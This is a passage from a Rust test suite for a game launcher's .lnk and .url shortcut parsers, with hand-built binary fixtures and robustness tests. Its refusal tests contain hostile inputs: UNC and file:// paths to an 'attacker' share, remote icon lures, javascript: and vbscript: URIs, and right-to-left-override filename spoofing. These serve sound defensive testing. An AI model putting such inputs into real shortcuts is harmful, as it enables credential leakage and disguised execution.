//! Tests for the shortcut parsers. `.lnk` fixtures are built byte by byte here, so the Windows
//! formats are tested on every platform.

use std::collections::HashMap;

use super::*;

// ---------------------------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------------------------

/// A fixed environment: a few Windows variables and a fake `PATH`.
struct TestEnv {
    vars: HashMap<&'static str, String>,
    programs: Vec<&'static str>,
    existing: Vec<&'static str>,
}

impl TestEnv {
    fn new() -> Self {
        let vars = [
            ("ProgramFiles", r"C:\Program Files"),
            ("SystemRoot", r"C:\Windows"),
            ("USERPROFILE", r"C:\Users\me"),
            ("APPDATA", r"C:\Users\me\AppData\Roaming"),
        ]
        .into_iter()
        .map(|(k, v)| (k, v.to_owned()))
        .collect();
        Self {
            vars,
            programs: vec![
                "env",
                "steam",
                "flatpak",
                "lutris",
                "heroic",
                "xdg-open",
                "gio",
                "wine",
                "gamemoderun",
                "mygame",
            ],
            existing: vec!["/opt/game/game"],
        }
    }

    fn with_var(mut self, name: &'static str, value: impl Into<String>) -> Self {
        self.vars.insert(name, value.into());
        self
    }
}

impl ShortcutEnv for TestEnv {
    fn var(&self, name: &str) -> Option<String> {
        assert!(
            HONOURED_VARIABLES.contains(&name),
            "only honoured variables are looked up, not {name}"
        );
        self.vars.get(name).cloned()
    }

    fn find_program(&self, program: &str) -> Option<String> {
        if program.starts_with('/') {
            return self.existing.contains(&program).then(|| program.to_owned());
        }
        self.programs
            .contains(&program)
            .then(|| format!("/usr/bin/{program}"))
    }
}

fn field(error: &CoreError) -> Option<&str> {
    match error {
        CoreError::Validation { field, .. } => field.as_deref(),
        _ => None,
    }
}

#[track_caller]
fn assert_invalid(result: CoreResult<Shortcut>, expected_field: &str) -> String {
    match result {
        Ok(shortcut) => panic!("expected an error for {expected_field}, got {shortcut:?}"),
        Err(error) => {
            assert_eq!(error.code(), "validation.invalid", "{error}");
            assert_eq!(field(&error), Some(expected_field), "{error}");
            let message = error.to_string();
            assert!(message.len() < 300, "the message is short: {message}");
            message
        }
    }
}

fn exe(path: &str) -> ShortcutTarget {
    ShortcutTarget::Executable {
        path: path.to_owned(),
        arguments: None,
        working_directory: None,
        wrapper: None,
    }
}

fn uri(uri: &str) -> ShortcutTarget {
    ShortcutTarget::Uri {
        uri: uri.to_owned(),
    }
}

/// A tiny deterministic generator for the mutation tests.
struct XorShift(u64);

impl XorShift {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    fn below(&mut self, n: usize) -> usize {
        (self.next() % n as u64) as usize
    }
}

// ---------------------------------------------------------------------------------------------
// .lnk byte builders
// ---------------------------------------------------------------------------------------------

const CLSID: [u8; 16] = [
    0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
];
const HAS_ID_LIST: u32 = 1 << 0;
const HAS_LINK_INFO: u32 = 1 << 1;
const IS_UNICODE: u32 = 1 << 7;
const FORCE_NO_LINK_INFO: u32 = 1 << 8;
const HAS_EXP_STRING: u32 = 1 << 9;
const HAS_EXP_ICON: u32 = 1 << 14;
const DIRECTORY: u32 = 0x10;
const ENV_BLOCK: u32 = 0xA000_0001;
const ICON_ENV_BLOCK: u32 = 0xA000_0007;

fn put_u32(out: &mut Vec<u8>, value: u32) {
    out.extend_from_slice(&value.to_le_bytes());
}

fn utf16z(text: &str) -> Vec<u8> {
    text.encode_utf16()
        .chain([0])
        .flat_map(u16::to_le_bytes)
        .collect()
}

fn set_u32(bytes: &mut [u8], offset: usize, value: u32) {
    bytes[offset..offset + 4].copy_from_slice(&value.to_le_bytes());
}

/// A `LinkInfo` with a local path: ANSI bytes, and a Unicode variant if given.
fn link_info(ansi: &[u8], unicode: Option<&str>) -> Vec<u8> {
    let header = if unicode.is_some() { 0x24 } else { 0x1C };
    let mut body = Vec::new();
    let volume_offset = header + body.len();
    put_u32(&mut body, 0x11); // VolumeIDSize
    put_u32(&mut body, 3); // DRIVE_FIXED
    put_u32(&mut body, 0x1234); // serial
    put_u32(&mut body, 0x10); // VolumeLabelOffset
    body.push(0);
    let base_offset = header + body.len();
    body.extend_from_slice(ansi);
    body.push(0);
    let suffix_offset = header + body.len();
    body.push(0);
    let mut unicode_offsets = Vec::new();
    if let Some(unicode) = unicode {
        unicode_offsets.push(header + body.len());
        body.extend(utf16z(unicode));
        unicode_offsets.push(header + body.len());
        body.extend([0, 0]);
    }
    let mut out = Vec::new();
    put_u32(&mut out, (header + body.len()) as u32);
    put_u32(&mut out, header as u32);
    put_u32(&mut out, 1); // VolumeIDAndLocalBasePath
    put_u32(&mut out, volume_offset as u32);
    put_u32(&mut out, base_offset as u32);
    put_u32(&mut out, 0); // CommonNetworkRelativeLinkOffset
    put_u32(&mut out, suffix_offset as u32);
    for offset in unicode_offsets {
        put_u32(&mut out, offset as u32);
    }
    out.extend(body);
    out
}

/// A `LinkInfo` with only a network share.
fn network_link_info() -> Vec<u8> {
    let mut out = Vec::new();
    put_u32(&mut out, 0x1C + 20);
    put_u32(&mut out, 0x1C);
    put_u32(&mut out, 2); // CommonNetworkRelativeLinkAndPathSuffix
    put_u32(&mut out, 0);
    put_u32(&mut out, 0);
    put_u32(&mut out, 0x1C);
    put_u32(&mut out, 0);
    out.extend([0; 20]);
    out
}

/// An environment block (`EnvironmentVariableDataBlock` or `IconEnvironmentDataBlock`).
fn env_block(signature: u32, unicode: &str, ansi: &str) -> Vec<u8> {
    let mut out = Vec::new();
    put_u32(&mut out, 0x314);
    put_u32(&mut out, signature);
    let mut ansi_field = ansi.as_bytes().to_vec();
    ansi_field.resize(260, 0);
    out.extend(ansi_field);
    let mut unicode_field = utf16z(unicode);
    unicode_field.resize(520, 0);
    out.extend(unicode_field);
    out
}

#[derive(Default, Clone)]
pub(crate) struct Lnk {
    /// Flags beyond the ones the parts below imply.
    extra_flags: u32,
    attributes: u32,
    icon_index: i32,
    id_list: Option<Vec<u8>>,
    link_info: Option<Vec<u8>>,
    unicode: bool,
    /// Name, relative path, working dir, arguments, icon location.
    strings: [Option<String>; 5],
    extra: Vec<Vec<u8>>,
    no_terminal: bool,
}

impl Lnk {
    /// A Unicode link to `path` through its `LinkInfo` (ANSI and Unicode paths).
    pub(crate) fn to(path: &str) -> Self {
        Self {
            link_info: Some(link_info(path.as_bytes(), Some(path))),
            unicode: true,
            ..Self::default()
        }
    }

    pub(crate) fn arguments(mut self, arguments: &str) -> Self {
        self.strings[3] = Some(arguments.to_owned());
        self
    }

    pub(crate) fn working_dir(mut self, dir: &str) -> Self {
        self.strings[2] = Some(dir.to_owned());
        self
    }

    fn icon(mut self, location: &str, index: i32) -> Self {
        self.strings[4] = Some(location.to_owned());
        self.icon_index = index;
        self
    }

    pub(crate) fn build(&self) -> Vec<u8> {
        let mut flags = self.extra_flags;
        if self.id_list.is_some() {
            flags |= HAS_ID_LIST;
        }
        if self.link_info.is_some() {
            flags |= HAS_LINK_INFO;
        }
        if self.unicode {
            flags |= IS_UNICODE;
        }
        for (bit, string) in self.strings.iter().enumerate() {
            if string.is_some() {
                flags |= 1 << (2 + bit);
            }
        }
        let mut out = vec![0; 76];
        set_u32(&mut out, 0, 0x4C);
        out[4..20].copy_from_slice(&CLSID);
        set_u32(&mut out, 20, flags);
        set_u32(&mut out, 24, self.attributes);
        out[56..60].copy_from_slice(&self.icon_index.to_le_bytes());
        if let Some(id_list) = &self.id_list {
            out.extend((id_list.len() as u16).to_le_bytes());
            out.extend(id_list);
        }
        if let Some(info) = &self.link_info {
            out.extend(info);
        }
        for string in self.strings.iter().flatten() {
            if self.unicode {
                let units: Vec<u16> = string.encode_utf16().collect();
                out.extend((units.len() as u16).to_le_bytes());
                out.extend(units.iter().flat_map(|u| u.to_le_bytes()));
            } else {
                out.extend((string.len() as u16).to_le_bytes());
                out.extend(string.as_bytes());
            }
        }
        for block in &self.extra {
            out.extend(block);
        }
        if !self.no_terminal {
            out.extend([0; 4]);
        }
        out
    }
}

pub(crate) fn parse_lnk(bytes: &[u8]) -> CoreResult<Shortcut> {
    parse(ShortcutFormat::Lnk, bytes, &TestEnv::new())
}

/// A link that uses every structure: ID list, `LinkInfo`, all strings, both environment blocks.
fn full_lnk() -> Lnk {
    Lnk {
        extra_flags: HAS_EXP_STRING | HAS_EXP_ICON,
        id_list: Some(vec![
            0x14, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 0, 0,
        ]),
        strings: [
            Some("A game".to_owned()),
            Some(r"..\Games\game.exe".to_owned()),
            None,
            None,
            None,
        ],
        extra: vec![
            env_block(ENV_BLOCK, r"%ProgramFiles%\Game\game.exe", ""),
            env_block(ICON_ENV_BLOCK, r"%ProgramFiles%\Game\game.ico", ""),
        ],
        ..Lnk::to(r"C:\Program Files\Game\game.exe")
    }
    .arguments(r#"-windowed --profile "My Profile""#)
    .working_dir(r"%ProgramFiles%\Game")
    .icon(r"C:\Program Files\Game\other.ico", 2)
}

// ---------------------------------------------------------------------------------------------
// .lnk
// ---------------------------------------------------------------------------------------------

#[test]
fn lnk_resolves_target_arguments_working_dir_and_icon() {
    let shortcut = parse_lnk(&full_lnk().build()).unwrap();
    assert_eq!(
        shortcut.target,
        ShortcutTarget::Executable {
            path: r"C:\Program Files\Game\game.exe".to_owned(),
            arguments: Some(r#"-windowed --profile "My Profile""#.to_owned()),
            working_directory: Some(r"C:\Program Files\Game".to_owned()),
            wrapper: None,
        }
    );
    assert!(shortcut.target.is_direct_executable());
    // HasExpIcon: the icon environment block wins over the icon location string.
    assert_eq!(
        shortcut.icon,
        Some(IconHint::File {
            path: r"C:\Program Files\Game\game.ico".to_owned(),
            index: 2,
        })
    );
    assert_eq!(shortcut.name, None);
}

#[test]
fn lnk_ansi_strings_and_ansi_link_info_are_read_when_ascii() {
    let lnk = Lnk {
        link_info: Some(link_info(br"C:\Games\game.exe", None)),
        unicode: false,
        ..Lnk::default()
    }
    .arguments("-fullscreen");
    let shortcut = parse_lnk(&lnk.build()).unwrap();
    let ShortcutTarget::Executable {
        path, arguments, ..
    } = shortcut.target
    else {
        panic!("not an executable")
    };
    assert_eq!(path, r"C:\Games\game.exe");
    assert_eq!(arguments.as_deref(), Some("-fullscreen"));
    // No icon location: the target's own icon.
    assert_eq!(
        shortcut.icon,
        Some(IconHint::File {
            path: r"C:\Games\game.exe".to_owned(),
            index: 0
        })
    );
}

#[test]
fn lnk_prefers_the_unicode_path_and_refuses_an_undecodable_code_page() {
    let mut lnk = Lnk::to(r"C:\Játékok\game.exe");
    lnk.link_info = Some(link_info(
        b"C:\\J\xE1t\xE9kok\\game.exe",
        Some(r"C:\Játékok\game.exe"),
    ));
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Játékok\game.exe")
    );

    lnk.link_info = Some(link_info(b"C:\\J\xE1t\xE9kok\\game.exe", None));
    let message = assert_invalid(parse_lnk(&lnk.build()), "target");
    assert!(message.contains("code page"), "{message}");

    // A non-ASCII ANSI string in StringData is refused too.
    let lnk = Lnk {
        link_info: Some(link_info(br"C:\Games\game.exe", None)),
        strings: [None, None, None, Some("caf\u{e9}".to_owned()), None],
        ..Lnk::default()
    };
    let mut bytes = lnk.build();
    let at = bytes.len() - 4 - 1;
    bytes[at] = 0xE9; // the encoded "é" was two bytes; make it one Latin-1 byte plus garbage
    assert!(parse_lnk(&bytes).is_err());
}

#[test]
fn lnk_environment_target_wins_and_falls_back_to_link_info() {
    let mut lnk = Lnk::to(r"C:\Old\game.exe");
    lnk.extra_flags = HAS_EXP_STRING;
    lnk.extra = vec![env_block(ENV_BLOCK, r"%programfiles%\Game\game.exe", "")];
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Program Files\Game\game.exe"),
        "names compare without regard to case"
    );

    // An ANSI-only environment target.
    lnk.extra = vec![env_block(ENV_BLOCK, "", r"%SystemRoot%\game.exe")];
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Windows\game.exe")
    );

    // Without HasExpString the block is ignored.
    lnk.extra_flags = 0;
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Old\game.exe")
    );

    // An unknown variable stays as written, so the path is not absolute: LinkInfo is used.
    lnk.extra_flags = HAS_EXP_STRING;
    lnk.extra = vec![env_block(ENV_BLOCK, r"%NOPE%\game.exe", "")];
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Old\game.exe")
    );

    // A UNC environment target is never used; the local path is.
    lnk.extra = vec![env_block(ENV_BLOCK, r"\\attacker\share\game.exe", "")];
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        exe(r"C:\Old\game.exe")
    );

    // With no LinkInfo, the environment target's own error is shown.
    lnk.link_info = None;
    let message = assert_invalid(parse_lnk(&lnk.build()), "target");
    assert!(message.contains("UNC"), "{message}");
    lnk.extra = vec![env_block(ENV_BLOCK, r"%NOPE%\game.exe", "")];
    assert_invalid(parse_lnk(&lnk.build()), "target");
}

#[test]
fn lnk_expansion_is_one_pass_and_bounded() {
    let env = TestEnv::new()
        .with_var("APPDATA", "%APPDATA%")
        .with_var("USERPROFILE", "%USERPROFILE%%USERPROFILE%");
    assert_eq!(lnk::expand("%APPDATA%", &env).unwrap(), "%APPDATA%");
    assert_eq!(
        lnk::expand("a%USERPROFILE%b", &env).unwrap(),
        "a%USERPROFILE%%USERPROFILE%b"
    );
    let env = TestEnv::new();
    assert_eq!(lnk::expand("100%", &env).unwrap(), "100%");
    assert_eq!(lnk::expand("%%", &env).unwrap(), "%%");
    assert_eq!(lnk::expand("%", &env).unwrap(), "%");
    // An unknown name keeps its closing % as the start of the next name.
    assert_eq!(
        lnk::expand("%a%SystemRoot%", &env).unwrap(),
        "%aC:\\Windows"
    );
    assert_eq!(
        lnk::expand("%Path%", &env).unwrap(),
        "%Path%",
        "not honoured"
    );
    // Long values are refused, not built.
    let env = TestEnv::new().with_var("APPDATA", "x".repeat(30_000));
    let text = "%APPDATA%".repeat(20);
    assert!(lnk::expand(&text, &env).is_err());
}

#[test]
fn lnk_refuses_folders_other_files_network_and_shell_items() {
    let mut lnk = Lnk::to(r"C:\Games");
    lnk.attributes = DIRECTORY;
    let message = assert_invalid(parse_lnk(&lnk.build()), "target");
    assert!(message.contains("folder"), "{message}");

    let message = assert_invalid(parse_lnk(&Lnk::to(r"C:\Games\run.bat").build()), "target");
    assert!(message.contains(".exe"), "{message}");

    let lnk = Lnk {
        link_info: Some(network_link_info()),
        ..Lnk::default()
    };
    let message = assert_invalid(parse_lnk(&lnk.build()), "target");
    assert!(message.contains("network"), "{message}");

    let lnk = Lnk {
        id_list: Some(vec![2, 0, 0, 0]),
        ..Lnk::default()
    };
    let message = assert_invalid(parse_lnk(&lnk.build()), "target");
    assert!(message.contains("no file path"), "{message}");

    let message = assert_invalid(parse_lnk(&Lnk::default().build()), "target");
    assert!(message.contains("no target"), "{message}");

    // ForceNoLinkInfo: the LinkInfo is skipped.
    let mut lnk = Lnk::to(r"C:\Games\game.exe");
    lnk.extra_flags = FORCE_NO_LINK_INFO;
    assert_invalid(parse_lnk(&lnk.build()), "target");
}

#[test]
fn lnk_refuses_unc_device_and_hidden_characters() {
    for path in [
        r"\\server\share\game.exe",
        r"\\?\C:\game.exe",
        r"\\.\C:\game.exe",
        "C:\\Games\\\u{202e}exe.gnp",
        "C:\\Games\\a\u{0}b.exe",
        r"C:\Games\game.exe:stream",
    ] {
        assert_invalid(parse_lnk(&Lnk::to(path).build()), "target");
    }
    for arguments in ["-a\u{0}b", "-a\nb", "\u{202e}-a", "-a\u{1b}[31m"] {
        let lnk = Lnk::to(r"C:\Games\game.exe").arguments(arguments);
        assert_invalid(parse_lnk(&lnk.build()), "launch_arguments");
    }
    let lnk = Lnk::to(r"C:\Games\game.exe").working_dir(r"\\server\share");
    assert_invalid(parse_lnk(&lnk.build()), "working_directory");
    let lnk = Lnk::to(r"C:\Games\game.exe").working_dir("relative");
    assert_invalid(parse_lnk(&lnk.build()), "working_directory");
}

#[test]
fn lnk_icon_hints() {
    let lnk = Lnk::to(r"C:\Games\game.exe").icon(r"%SystemRoot%\system32\shell32.dll", -3);
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().icon,
        Some(IconHint::File {
            path: r"C:\Windows\system32\shell32.dll".to_owned(),
            index: -3
        })
    );
    // An unusable location gives no hint from it: the target's icon is used.
    let lnk = Lnk::to(r"C:\Games\game.exe").icon(r"%NOPE%\x.ico", 1);
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().icon,
        Some(IconHint::File {
            path: r"C:\Games\game.exe".to_owned(),
            index: 0
        })
    );
    // A UNC icon would connect to the host when read: the shortcut is refused.
    let lnk = Lnk::to(r"C:\Games\game.exe").icon(r"\\attacker\share\x.ico", 0);
    assert_invalid(parse_lnk(&lnk.build()), "icon");
    let lnk = Lnk::to(r"C:\Games\game.exe").icon("C:\\x\u{200b}.ico", 0);
    assert_invalid(parse_lnk(&lnk.build()), "icon");
}

#[test]
fn lnk_wrappers_and_uri_hand_offs() {
    let lnk = Lnk::to(r"C:\Windows\explorer.exe").arguments("steam://rungameid/570");
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        uri("steam://rungameid/570")
    );
    let lnk = Lnk::to(r"C:\Windows\explorer.exe")
        .arguments(r#""com.epicgames.launcher://apps/Fortnite?action=launch""#);
    assert_eq!(
        parse_lnk(&lnk.build()).unwrap().target,
        uri("com.epicgames.launcher://apps/Fortnite?action=launch")
    );
    // A hand-off to a denied scheme is refused, not turned into an executable.
    let lnk = Lnk::to(r"C:\Windows\explorer.exe").arguments("file:///C:/x.exe");
    assert_invalid(parse_lnk(&lnk.build()), "target");

    let lnk = Lnk::to(r"C:\Program Files (x86)\Steam\Steam.EXE").arguments("-applaunch 570");
    let shortcut = parse_lnk(&lnk.build()).unwrap();
    assert!(matches!(
        shortcut.target,
        ShortcutTarget::Executable {
            wrapper: Some(WrapperKind::Launcher),
            ..
        }
    ));
    assert!(!shortcut.target.is_direct_executable());
    assert_eq!(shortcut.icon, None, "a wrapper's own icon is no hint");

    let lnk = Lnk::to(r"C:\Windows\System32\cmd.exe").arguments("/c start game.exe");
    assert!(matches!(
        parse_lnk(&lnk.build()).unwrap().target,
        ShortcutTarget::Executable {
            wrapper: Some(WrapperKind::Interpreter),
            ..
        }
    ));
    // A URI argument to the game itself is just an argument.
    let lnk = Lnk::to(r"C:\Games\game.exe").arguments("steam://x");
    assert!(
        parse_lnk(&lnk.build())
            .unwrap()
            .target
            .is_direct_executable()
    );
}

#[test]
fn lnk_refuses_damaged_headers() {
    let good = full_lnk().build();
    for len in 0..76 {
        assert_invalid(parse_lnk(&good[..len]), "shortcut");
    }
    let mut bad = good.clone();
    set_u32(&mut bad, 0, 0x4D);
    assert_invalid(parse_lnk(&bad), "shortcut");
    let mut bad = good.clone();
    bad[19] = 0x47;
    assert_invalid(parse_lnk(&bad), "shortcut");
    assert_invalid(parse_lnk(b"[InternetShortcut]\nURL=steam://x"), "shortcut");
}

#[test]
fn lnk_refuses_lengths_and_offsets_out_of_bounds() {
    let base = Lnk::to(r"C:\Games\game.exe");
    let info_at = 76;

    // ID list longer than the file.
    let mut lnk = base.clone();
    lnk.id_list = Some(vec![0; 4]);
    let mut bytes = lnk.build();
    bytes[76..78].copy_from_slice(&0xFFFFu16.to_le_bytes());
    assert_invalid(parse_lnk(&bytes), "shortcut");

    // LinkInfoSize past the end, and huge.
    for size in [0x1000, u32::MAX] {
        let mut bytes = base.build();
        set_u32(&mut bytes, info_at, size);
        assert_invalid(parse_lnk(&bytes), "shortcut");
    }
    // LinkInfoHeaderSize between the two valid forms, and larger than the structure.
    for header in [0x20, 0x1000, 0] {
        let mut bytes = base.build();
        set_u32(&mut bytes, info_at + 4, header);
        assert_invalid(parse_lnk(&bytes), "shortcut");
    }
    // Offsets that point into the header (overlapping it) or past the structure.
    for (field, offset) in [
        (0x10, 4),
        (0x10, 0xFFFF),
        (0x1C, 8),
        (0x1C, 0x7FFF_FFFF),
        (0x20, 1),
    ] {
        let mut bytes = base.build();
        set_u32(&mut bytes, info_at + field, offset);
        assert_invalid(parse_lnk(&bytes), "shortcut");
    }
    // A Unicode path with no terminating NUL inside the structure.
    let mut info = link_info(br"C:\a.exe", Some(r"C:\a.exe"));
    let len = info.len();
    info.truncate(len - 4); // drop the Unicode NUL and the suffix
    let size = info.len() as u32;
    set_u32(&mut info, 0, size);
    set_u32(&mut info, 0x20, 0);
    let lnk = Lnk {
        link_info: Some(info),
        ..Lnk::default()
    };
    assert_invalid(parse_lnk(&lnk.build()), "shortcut");
    // An ANSI path with no NUL.
    let mut info = link_info(br"C:\a.exe", None);
    let len = info.len();
    info.truncate(len - 2);
    let size = info.len() as u32;
    set_u32(&mut info, 0, size);
    set_u32(&mut info, 0x18, 0);
    let lnk = Lnk {
        link_info: Some(info),
        ..Lnk::default()
    };
    assert_invalid(parse_lnk(&lnk.build()), "shortcut");

    // A string count far past the end.
    let mut bytes = base.clone().arguments("x").build();
    let at = bytes.len() - 4 - 2 - 2;
    bytes[at..at + 2].copy_from_slice(&0xFFFFu16.to_le_bytes());
    assert_invalid(parse_lnk(&bytes), "shortcut");
}

#[test]
fn lnk_refuses_invalid_utf16() {
    let mut bytes = Lnk::to(r"C:\Games\game.exe").arguments("ab").build();
    let at = bytes.len() - 4 - 4;
    bytes[at..at + 2].copy_from_slice(&0xD800u16.to_le_bytes()); // a lone surrogate
    assert_invalid(parse_lnk(&bytes), "shortcut");

    let mut info = link_info(br"C:\a.exe", Some(r"C:\a.exe"));
    let at = info.len() - 2 - 2 - 2 * 8; // the first unit of the Unicode path
    info[at..at + 2].copy_from_slice(&0xDC00u16.to_le_bytes());
    let lnk = Lnk {
        link_info: Some(info),
        ..Lnk::default()
    };
    assert_invalid(parse_lnk(&lnk.build()), "shortcut");
}

#[test]
fn lnk_extra_data_blocks_are_bounded() {
    let mut lnk = Lnk::to(r"C:\Games\game.exe");
    // Many small unknown blocks and no terminal block are fine.
    let mut unknown = Vec::new();
    put_u32(&mut unknown, 8);
    put_u32(&mut unknown, 0xA000_0003);
    lnk.extra = vec![unknown; 10_000];
    lnk.no_terminal = true;
    assert!(parse_lnk(&lnk.build()).is_ok());

    for (size, signature) in [
        (5, 0),
        (0xFFFF, 0xA000_0003),
        (u32::MAX, 0),
        (0x20, ENV_BLOCK),
    ] {
        let mut block = Vec::new();
        put_u32(&mut block, size);
        put_u32(&mut block, signature);
        block.extend([0; 24]);
        let mut lnk = Lnk::to(r"C:\Games\game.exe");
        lnk.extra = vec![block];
        assert_invalid(parse_lnk(&lnk.build()), "shortcut");
    }

    let mut lnk = Lnk::to(r"C:\Games\game.exe");
    lnk.extra = vec![
        env_block(ENV_BLOCK, r"C:\a.exe", ""),
        env_block(ENV_BLOCK, r"C:\b.exe", ""),
    ];
    assert_invalid(parse_lnk(&lnk.build()), "shortcut");
}

#[test]
fn lnk_never_panics_on_truncated_or_mutated_files() {
    let good = full_lnk().build();
    for len in 0..=good.len() {
        let _ = parse_lnk(&good[..len]);
    }
    let mut rng = XorShift(0x9E37_79B9_7F4A_7C15);
    for _ in 0..5_000 {
        let mut bytes = good.clone();
        for _ in 0..=rng.below(8) {
            let at = rng.below(bytes.len());
            bytes[at] = rng.next() as u8;
        }
        // Lengths and offsets are the interesting places: sometimes write a whole u32.
        if rng.below(2) == 0 {
            let at = rng.below(bytes.len() - 4);
            let value = [0, 1, 4, 0x1C, 0x24, 0x314, 0xFFFF, u32::MAX][rng.below(8)];
            set_u32(&mut bytes, at, value);
        }
        if let Ok(shortcut) = parse_lnk(&bytes) {
            // Whatever passes, passed the checks.
            if let ShortcutTarget::Executable { path, .. } = &shortcut.target {
                assert!(path.as_bytes()[1] == b':', "{path:?}");
            }
        }
    }
    for len in [0, 1, 75, 76, 77, 200, 4096] {
        let noise: Vec<u8> = (0..len).map(|_| rng.next() as u8).collect();
        let mut with_header = good[..76.min(good.len())].to_vec();
        with_header.extend(&noise);
        let _ = parse_lnk(&noise);
        let _ = parse_lnk(&with_header);
    }
}

#[test]
fn lnk_size_cap() {
    let mut bytes = Lnk::to(r"C:\Games\game.exe").build();
    bytes.resize(MAX_LNK_BYTES as usize, 0);
    assert!(
        parse_lnk(&bytes).is_ok(),
        "padding after the terminal block is ignored"
    );
    bytes.push(0);
    let message = assert_invalid(parse_lnk(&bytes), "shortcut");
    assert!(message.contains("1024 KiB"), "{message}");
}

// ---------------------------------------------------------------------------------------------
// .url
// ---------------------------------------------------------------------------------------------

fn parse_url(text: &str) -> CoreResult<Shortcut> {
    parse(ShortcutFormat::Url, text.as_bytes(), &TestEnv::new())
}

#[test]
fn url_uri_and_icon() {
    let shortcut = parse_url(
        "[{000214A0-0000-0000-C000-000000000046}]\r\nProp3=19,0\r\n[InternetShortcut]\r\n\
         IDList=\r\nURL=steam://rungameid/570\r\nIconFile=C:\\Program Files (x86)\\Steam\\\
         steam\\games\\abc.ico\r\nIconIndex=0\r\n",
    )
    .unwrap();
    assert_eq!(shortcut.target, uri("steam://rungameid/570"));
    assert_eq!(
        shortcut.icon,
        Some(IconHint::File {
            path: r"C:\Program Files (x86)\Steam\steam\games\abc.ico".to_owned(),
            index: 0
        })
    );
    // Case-insensitive names, spaces around `=`, quotes, comments.
    let shortcut = parse_url(
        "; comment\n[internetshortcut]\nurl = \"com.epicgames.launcher://apps/x?action=launch\"\n\
         iconindex = -5\nICONFILE=C:\\x.ico",
    )
    .unwrap();
    assert_eq!(
        shortcut.target,
        uri("com.epicgames.launcher://apps/x?action=launch")
    );
    assert_eq!(
        shortcut.icon,
        Some(IconHint::File {
            path: r"C:\x.ico".to_owned(),
            index: -5
        })
    );
    // A web icon is never fetched; a URL is kept as a URI for the launcher's allowlist.
    let shortcut = parse_url(
        "[InternetShortcut]\nURL=https://example.com/\nIconFile=https://example.com/x.ico",
    )
    .unwrap();
    assert_eq!(shortcut.target, uri("https://example.com/"));
    assert_eq!(shortcut.icon, None);
}

#[test]
fn url_file_urls_to_an_exe_are_executables() {
    for (url, path) in [
        (
            "file:///C:/Games/My%20Game/game.exe",
            r"C:\Games\My Game\game.exe",
        ),
        ("file://localhost/C:/game.EXE", r"C:\game.EXE"),
        ("FILE:///D|/game.exe", r"D:\game.exe"),
        ("file:/C:/game.exe", r"C:\game.exe"),
        ("file:C:/J%C3%A1t%C3%A9k/game.exe", r"C:\Játék\game.exe"),
    ] {
        let shortcut = parse_url(&format!("[InternetShortcut]\nURL={url}")).unwrap();
        assert_eq!(shortcut.target, exe(path), "{url}");
    }
    let shortcut = parse_url("[InternetShortcut]\nURL=file:///C:/Steam/steam.exe").unwrap();
    assert!(!shortcut.target.is_direct_executable());
}

#[test]
fn url_refuses_hostile_and_unusable_urls() {
    for url in [
        "file://attacker/share/game.exe",
        "file:////attacker/share/game.exe",
        "file:///%5C%5Cattacker/share/game.exe",
        "file:///C:/Games/notes.txt",
        "file:///C:/Games/",
        "file:///C:/game.exe?x=1",
        "file:///C:/game%00.exe",
        "file:///C:/game%2.exe",
        "file:///C:/game%+1.exe",
        "file:///C:/g%FFame.exe",
        "file:///C:/ga\u{202e}me.exe",
        "javascript:alert(1)",
        "data:text/html,x",
        "vbscript:x",
        "C:\\Games\\game.exe",
        "steam://run game",
        "nothing",
    ] {
        assert_invalid(
            parse_url(&format!("[InternetShortcut]\nURL={url}")),
            "target",
        );
    }
    // Huge URLs are refused without being echoed.
    let huge = format!("javascript:{}", "a".repeat(60_000));
    let message = assert_invalid(
        parse_url(&format!("[InternetShortcut]\nURL={huge}")),
        "target",
    );
    assert!(!message.contains("aaaa"));
}

#[test]
fn url_refuses_malformed_files() {
    for text in [
        "",
        "URL=steam://x",
        "[InternetShortcut]\n",
        "[InternetShortcut]\nURL=",
        "[InternetShortcut]\nURL=steam://a\nURL=steam://b",
        "[InternetShortcut]\nURL=steam://a\n[Other]\n[InternetShortcut]\nIconIndex=1",
        "[InternetShortcut]\nURL=steam://a\nIconIndex=one",
        "[InternetShortcut]\nURL=steam://a\0",
    ] {
        assert_invalid(parse_url(text), "shortcut");
    }
    assert_invalid(
        parse(
            ShortcutFormat::Url,
            b"[InternetShortcut]\nURL=steam://caf\xE9",
            &TestEnv::new(),
        ),
        "shortcut",
    );
    // A UNC icon is refused, a relative one gives no hint.
    assert_invalid(
        parse_url("[InternetShortcut]\nURL=steam://a\nIconFile=\\\\host\\x.ico"),
        "icon",
    );
    assert_eq!(
        parse_url("[InternetShortcut]\nURL=steam://a\nIconFile=x.ico")
            .unwrap()
            .icon,
        None
    );
}

#[test]
fn url_encodings_and_size_cap() {
    let text = "[InternetShortcut]\r\nURL=steam://rungameid/570\r\n";
    let mut bom = b"\xEF\xBB\xBF".to_vec();
    bom.extend(text.as_bytes());
    assert_eq!(
        parse(ShortcutFormat::Url, &bom, &TestEnv::new())
            .unwrap()
            .target,
        uri("steam://rungameid/570")
    );
    let mut utf16 = vec![0xFF, 0xFE];
    utf16.extend(text.encode_utf16().flat_map(u16::to_le_bytes));
    assert_eq!(
        parse(ShortcutFormat::Url, &utf16, &TestEnv::new())
            .unwrap()
            .target,
        uri("steam://rungameid/570")
    );
    utf16.push(0);
    assert_invalid(
        parse(ShortcutFormat::Url, &utf16, &TestEnv::new()),
        "shortcut",
    );
    let mut lone = vec![0xFF, 0xFE];
    lone.extend(0xD800u16.to_le_bytes());
    assert_invalid(
        parse(ShortcutFormat::Url, &lone, &TestEnv::new()),
        "shortcut",
    );

    let mut big = text.as_bytes().to_vec();
